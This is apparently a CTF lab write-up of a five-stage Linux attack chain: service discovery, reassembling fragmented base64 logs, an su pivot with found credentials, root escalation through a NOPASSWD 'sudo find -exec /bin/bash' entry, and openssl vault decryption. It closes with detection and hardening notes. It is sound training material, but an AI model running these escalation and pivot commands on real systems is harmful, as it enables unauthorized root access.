# Linux Hard â€” Level 45: The Grand Capstone

- **Platform:** RedTeamXperience (CICSA V4.INE LITE course)
- **Module:** Part 1: Threats and Vulnerability Management
- **Difficulty / Points:** **Hard** / 350 pts â€” the course capstone (full 5-stage attack chain)
- **Date solved:** 2026-12-11
- **Flag:** `CTF{REDACTED}` (flag redacted; copy from the terminal — contains lowercase-l look-alikes and no zeros)

## Objective
Chain five techniques end-to-end to breach a root vault: (1) discover an internal microservice, (2) reassemble a flag bundle shattered across 1000 decoy log files with a Bash pipeline, (3) pivot laterally to an operator account with recovered creds, (4) escalate to root via a `sudo find` GTFOBins entry, (5) decrypt the AES-256-CBC vault with the recovered passphrase.

## Key concepts (glossary)
- **microservice enumeration** (`ss -tlnp` lists listening TCP sockets; `nc host port` opens a raw connection to read its banner/output).
- **anti-forensics fragmentation** (the payload is split into indexed chunks scattered among decoys; real fragments are tagged with a marker â€” `MAGIC_HEADER` â€” so you carve and reassemble them).
- **Bash reassembly pipeline** (`grep -rl` find real files â†’ `grep -rh` pull `DATA:` lines â†’ `sort -k2 -n` order by numeric index â†’ `awk '{print $3}'` take the base64 field â†’ `tr -d '\n'` glue into one string â†’ `base64 -d | gunzip` decode+decompress).
- **lateral movement** (`su - sec_operator` â€” use a found password to become a *different*, still-unprivileged user; a sideways step, not root).
- **GTFOBins `find` privesc** (`find` has `-exec <cmd> \;` which runs any command; when `find` is allowed via `sudo` NOPASSWD, `-exec /bin/bash \;` spawns a **root shell** that inherits root).
- **OpenSSL symmetric decryption** (`openssl enc -d -aes-256-cbc -pbkdf2 -in file.enc -k 'passphrase'` â€” PBKDF2 derives the AES key from the passphrase; must run as root to read the root-owned vault).

## Phased approach
```
Stage 1  recon   â†’ ss -tlnp = 127.0.0.1:45454 ; nc to it = alert log â†’ /var/log/shattered_incident/
Stage 2  carve   â†’ 1000 files, 87 real (MAGIC_HEADER) ; grep DATA: | sort -k2 -n | awk $3 | tr -d \n | base64 -d | gunzip
                   â†’ incident report: vault path + AES passphrase + sec_operator creds (NOPASSWD find hint)
Stage 3  pivot   â†’ su - sec_operator (<OPERATOR-PASS-REDACTED>)
Stage 4  privesc â†’ sudo -l = (ALL) NOPASSWD /usr/bin/find ; sudo find /root/.vault -maxdepth 0 -exec /bin/bash \; â†’ uid=0
Stage 5  decrypt â†’ openssl enc -d -aes-256-cbc -pbkdf2 -in /root/.vault/master_flag.enc -k '<passphrase>' â†’ FLAG ðŸŽ¯
```

## Trail
```
ss -tlnp â”€â”€â–¶ 127.0.0.1:45454 LISTEN
   â”‚
nc 127.0.0.1 45454 â”€â”€â–¶ "[CRITICAL ALERT]" â”€â”€â–¶ /var/log/shattered_incident/ (assemble via MAGIC_HEADER + DATA lines)
   â”‚
grep -rl MAGIC_HEADER â”€â”€â–¶ 87 real files (of 1000)
grep -rh "^DATA: " $(those) | sort -k2 -n â”€â”€â–¶ indices 0..86, chunks "H4sIA KYTHG sC/6W ... gIAAA =="
   â”‚ awk '{print $3}' | tr -d '\n' | base64 -d | gunzip
   â–¼
INCIDENT REPORT:
  Artifact:  /root/.vault/master_flag.enc   (AES-256-CBC, PBKDF2)
  Passphrase: <PASSPHRASE-REDACTED>
  Operator:   sec_operator / <OPERATOR-PASS-REDACTED>   (sudo find NOPASSWD)
   â”‚
su - sec_operator â”€â”€â–¶ sec_operator@...
sudo -l â”€â”€â–¶ (ALL) NOPASSWD: /usr/bin/find
sudo find /root/.vault -maxdepth 0 -exec /bin/bash \; â”€â”€â–¶ root@... ; id = uid=0(root)
   â”‚
openssl enc -d -aes-256-cbc -pbkdf2 -in /root/.vault/master_flag.enc -k '<PASSPHRASE-REDACTED>'
   â–¼
CTF{REDACTED} ðŸŽ¯
```

## Commands and their purpose

| # | Stage | Command | Purpose |
|---|---|---|---|
| 1 | 1 | `ss -tlnp` | List listening TCP sockets â†’ internal service `127.0.0.1:45454` |
| 2 | 1 | `nc 127.0.0.1 45454` | Read the breach alert log â†’ points to `/var/log/shattered_incident/` |
| 3 | 2 | `grep -rl "MAGIC_HEADER" /var/log/shattered_incident/` | Filenames of the **real** fragments (87 of 1000) |
| 4 | 2 | `grep -rh "^DATA: " $(grep -rl "MAGIC_HEADER" /var/log/shattered_incident/) \| sort -k2 -n` | Pull `DATA:` lines from real files, **sort by numeric index** (field 2) |
| 5 | 2 | `... \| awk '{print $3}' \| tr -d '\n' \| base64 -d \| gunzip` | Keep the base64 field, glue into one string, decode + decompress â†’ incident report |
| 6 | 3 | `su - sec_operator` | Pivot with recovered password `<OPERATOR-PASS-REDACTED>` |
| 7 | 4 | `sudo -l` | Confirm `(ALL) NOPASSWD: /usr/bin/find` |
| 8 | 4 | `sudo find /root/.vault -maxdepth 0 -exec /bin/bash \;` | GTFOBins: `find -exec` spawns a **root shell** |
| 9 | 4 | `id` | Verify `uid=0(root)` |
| 10 | 5 | `openssl enc -d -aes-256-cbc -pbkdf2 -in /root/.vault/master_flag.enc -k '<passphrase>'` | Decrypt the vault â†’ master flag |

### The full Stage-2 one-liner
```bash
grep -rh "^DATA: " $(grep -rl "MAGIC_HEADER" /var/log/shattered_incident/) \
  | sort -k2 -n | awk '{print $3}' | tr -d '\n' | base64 -d | gunzip
```

## Mistakes / traps avoided
- **Sort before gluing:** the chunks are scattered across 87 files in random filename order; without `sort -k2 -n` (numeric, on the index field) the concatenated base64 is out of order and `gunzip` fails with *"not in gzip format."* Always verify the index column runs 0,1,2,â€¦ with no gaps before decoding.
- **`tr -d '\n'`:** base64 must be one continuous string before `base64 -d`; stray newlines between chunks corrupt the decode. (If spaces sneak in, use `tr -d ' \n'`.)
- **Quote the passphrase in single quotes:** `<PASSPHRASE-REDACTED>` contains `!` (bash history expansion) and `#` (comment) â€” `'...'` protects both; double quotes would still trip on `!`.
- **`find` privesc escaping:** `-exec /bin/bash \;` â€” the `;` must be escaped (`\;`) so bash passes it to `find` instead of ending the command. `-maxdepth 0` matches just `/root/.vault` so `find` iterates exactly once.
- **Fallback if no shell wanted:** `sudo find /root/.vault/master_flag.enc -exec openssl enc -d -aes-256-cbc -pbkdf2 -in {} -k '<passphrase>' \;` decrypts *as root* in a single command.
- **Look-alikes:** two lowercase `l`, digits `2`/`4`, no zeros â€” copy from the terminal.

## Takeaways
- **Why this is the capstone:** it stitches together every skill the series taught â€” socket recon (L21/L38), Bash pipelines + base64/gzip assembly (L31/L39/L41), credential hunting + pivot (L36), sudo/GTFOBins privesc (L26/L28/L42), and OpenSSL decryption (L25/L30). Each stage's output is the next stage's input â€” a realistic kill-chain, not an isolated trick.
- **Security angle (blue/detection):**
  - **Recon** â€” a new/unexpected listener on loopback and an `ss`/`netstat` sweep are low-signal alone but part of the chain.
  - **Log tampering** â€” 1000 planted decoys around a `MAGIC_HEADER` is **T1070** (indicator removal) + **T1027** (obfuscated/split data); defenders reassemble exfil the same way.
  - **Lateral movement** â€” `su - sec_operator` with a leaked password = **T1078** (valid accounts); alert on interactive `su` to service/operator accounts.
  - **Privesc** â€” `sudo find ... -exec /bin/bash` is a textbook **T1548.003** GTFOBins IOC; `sudo` command logging + a `find` NOPASSWD rule in `sudoers` is a config-audit finding on its own (never grant NOPASSWD on shell-capable binaries like `find`, `vi`, `awk`, `tar`).
  - **Vault access** â€” `openssl enc -d` on a `/root/.vault/*.enc` = **T1555** (credentials from password stores) / **T1005** (data from local system).
  - **Hardening:** least-privilege sudoers (no `find`), don't store plaintext passphrases/creds in logs, encrypt-at-rest keys in an HSM/keyring not a decodable log bundle, and file-integrity + auth monitoring across the whole chain.
